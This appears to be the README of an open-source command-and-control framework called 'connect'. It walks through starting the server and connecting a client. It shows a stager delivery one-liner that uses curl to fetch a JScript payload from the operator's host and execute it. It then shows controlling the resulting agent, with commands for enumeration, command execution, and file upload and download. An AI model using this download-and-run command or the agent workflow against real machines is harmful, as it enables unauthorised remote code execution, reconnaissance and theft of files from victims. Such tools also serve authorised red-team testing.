![](https://imgur.com/dnXq75N)

# How To
For additional information feel free to reach out to [@Skyler Knecht](twitter.com/skylerknecht)

## Start The Server
```
~# python3 -m connect.server 10.10.13.37 1337
[+] Generated client args: http://10.10.13.37:1337/ 1032494853
```

## Connect The Client
```
~# python3 -m connect.client.cli http://10.10.13.37:1337/ 1032494853
connect~#
```

## Spawn a Agent
```
# the stagers command will retrieve all stagers
connect~# stagers

          ╷
   Name   │                                  Delivery
╶─────────┼────────────────────────────────────────────────────────────────────────────╴
  jscript │ curl http://10.10.13.37/9482301312 -o meDpMXOFdn.js && meDpMXOFdn.js

# if successfully executed, the delivery command will spawn a new agent.
[+] Rodney Payne is connected

```

## Agent Interaction
```
# the agents command will retrieve all agents.
connect~# agents

         Name         │ Check In Delta │   Username    │ Hostname │ PID  │ Integrity  
╶─────────────────────┼────────────────┼───────────────┼──────────┼──────┼───────────╴
      Rodney Payne    │ 133 second(s)  │     ....      │   ....   │ .... │   ....   

# '*' is a shortcut for interact and will start agent interaction when provided the name of an agent.
connect~# *"Rodney Payne"

# alternatively, you can also use the interact command.
connect~# interact "Rodney Payne"

# interaction will spawn a new prompt where '?' will print all available commands.
(Rodney Payne)~# ?
Documented commands (use 'help -v' for verbose/'help <topic>' for details):

Agent
······································································································
delay                 Change the sleep and jitter to alter the check_in interval.                     

Enumeration
······································································································
dir                   List the contents and properties of a directory.                                
hostname              Retrieve the hostname of the machine.                                           
os                    Retrieve the operating system's product and build information.                  
whoami                Retrieve the username of the user.                                              

Execution
······································································································
cmd                   Execute a command.                                                              

Files
······································································································
delfile               List the contents and properties of a directory.                                
download              Download a remote file.                                                         
upload                Uploads a file to the remote machine.

# executing one of the commands within the interaction prompt will schedule a job to be sent to the agent.
(Rodney Payne)~# whoami
[*] Sent job Whoami to Rodney Payne

# if successful, the job will return results.
[*] Whoami job results from Rodney Payne:
DOMAIN.local\RPAYNE
```
